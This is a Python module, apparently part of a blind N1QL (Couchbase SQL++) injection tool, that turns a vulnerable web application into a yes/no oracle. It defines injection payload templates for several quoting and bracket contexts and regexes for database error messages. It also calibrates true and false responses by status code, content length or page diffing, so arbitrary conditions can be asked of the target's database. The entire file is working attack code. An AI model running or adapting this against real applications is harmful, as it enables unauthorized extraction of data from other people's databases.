"""Turn the application into a yes/no oracle: does this N1QL condition hold?"""

import difflib
import re
import threading

from .target import fingerprint

# How the injected condition is attached. {v} is the original value, {c} the condition.
CONTEXTS = [
    ("single-quoted string", "{v}' AND ({c}) AND '1'='1", '"'),
    ("double-quoted string", '{v}" AND ({c}) AND "1"="1', "'"),
    ("number", "{v} AND ({c})", '"'),
    ("single-quoted string, rest commented out", "{v}' AND ({c}) -- ", '"'),
    ("double-quoted string, rest commented out", '{v}" AND ({c}) -- ', "'"),
    ("single-quoted string inside brackets", "{v}') AND ({c}) AND ('1'='1", '"'),
    ("number inside brackets", "{v}) AND ({c}) AND (1=1", '"'),
]

ERROR_SIGNS = re.compile(r"syntax error|\"code\":\s*3000|N1QL|couchbase|cbq-engine|Encountered|at:\s|near line \d+|"
                         r"Ambiguous reference|keyspace not found|SQL\+\+", re.I)


class OracleError(Exception):
    pass


class Oracle:
    """Ask a condition, get True or False. Built from one TRUE and one FALSE sample of the same request."""

    def __init__(self, target, client, template, quote='"', true_regex=None, false_regex=None, retries=2):
        if "{c}" not in template:
            raise OracleError("the template must contain {c} where the condition goes")
        self.target, self.client, self.template, self.quote = target, client, template, quote
        self.true_regex = re.compile(true_regex, re.S) if true_regex else None
        self.false_regex = re.compile(false_regex, re.S) if false_regex else None
        self.retries = retries
        self.mode = None
        self.true_fp = self.false_fp = None
        self.requests = 0
        self._lock = threading.Lock()

    def payload(self, condition):
        return self.template.replace("{v}", self.target.value).replace("{c}", condition)

    def _fetch(self, condition):
        with self._lock:
            self.requests += 1
        return self.target.send(self.client, self.payload(condition))

    def calibrate(self):
        """Learn what TRUE and FALSE look like. Returns False when they cannot be told apart."""
        samples_true = [self._fetch(c) for c in ("1=1", "2=2")]
        samples_false = [self._fetch(c) for c in ("1=2", "2=1")]
        if any(s.error for s in samples_true + samples_false):
            raise OracleError("the target did not answer: " + next(s.error for s in samples_true + samples_false if s.error))
        if self.true_regex or self.false_regex:
            self.mode = "pattern"
            return all(self._by_regex(s) is True for s in samples_true) and \
                all(self._by_regex(s) is False for s in samples_false)
        t1, t2 = (fingerprint(s) for s in samples_true)
        f1, f2 = (fingerprint(s) for s in samples_false)
        self.true_fp, self.false_fp = t1, f1
        if t1[0] == t2[0] and f1[0] == f2[0] and t1[0] != f1[0]:
            self.mode = "status"
            return True
        if t1[0] >= 500 or t1[2] == f1[2]:
            return False
        stable = difflib.SequenceMatcher(None, t1[2][:4000], t2[2][:4000]).quick_ratio()
        apart = difflib.SequenceMatcher(None, t1[2][:4000], f1[2][:4000]).quick_ratio()
        if stable > apart + 0.01 or (t1[1] == t2[1] and f1[1] == f2[1] and t1[1] != f1[1]):
            self.mode = "content"
            return True
        return False

    def _by_regex(self, resp):
        if self.true_regex:
            return bool(self.true_regex.search(resp.text))
        return not self.false_regex.search(resp.text)

    def _judge(self, resp):
        if resp.error:
            return None
        if self.mode == "pattern":
            return self._by_regex(resp)
        fp = fingerprint(resp)
        if self.mode == "status":
            if fp[0] == self.true_fp[0]:
                return True
            return False if fp[0] == self.false_fp[0] else None
        if fp[0] != self.true_fp[0] and fp[0] != self.false_fp[0]:
            return None
        if fp[2] == self.true_fp[2]:
            return True
        if fp[2] == self.false_fp[2]:
            return False
        near_true = difflib.SequenceMatcher(None, fp[2][:4000], self.true_fp[2][:4000]).ratio()
        near_false = difflib.SequenceMatcher(None, fp[2][:4000], self.false_fp[2][:4000]).ratio()
        return near_true > near_false

    def ask(self, condition):
        """True, False, or raises when the answer looks like neither (for example the expression failed)."""
        for _ in range(self.retries + 1):
            verdict = self._judge(self._fetch(condition))
            if verdict is not None:
                return verdict
        raise OracleError(f"the answer to [{condition}] matched neither TRUE nor FALSE "
                          "(the expression may be invalid, or not allowed for the database user)")

    def describe(self):
        if self.mode == "status":
            return f"HTTP status ({self.true_fp[0]} when true, {self.false_fp[0]} when false)"
        if self.mode == "content":
            return f"page content ({self.true_fp[1]} bytes when true, {self.false_fp[1]} bytes when false)"
        return "the pattern you supplied"
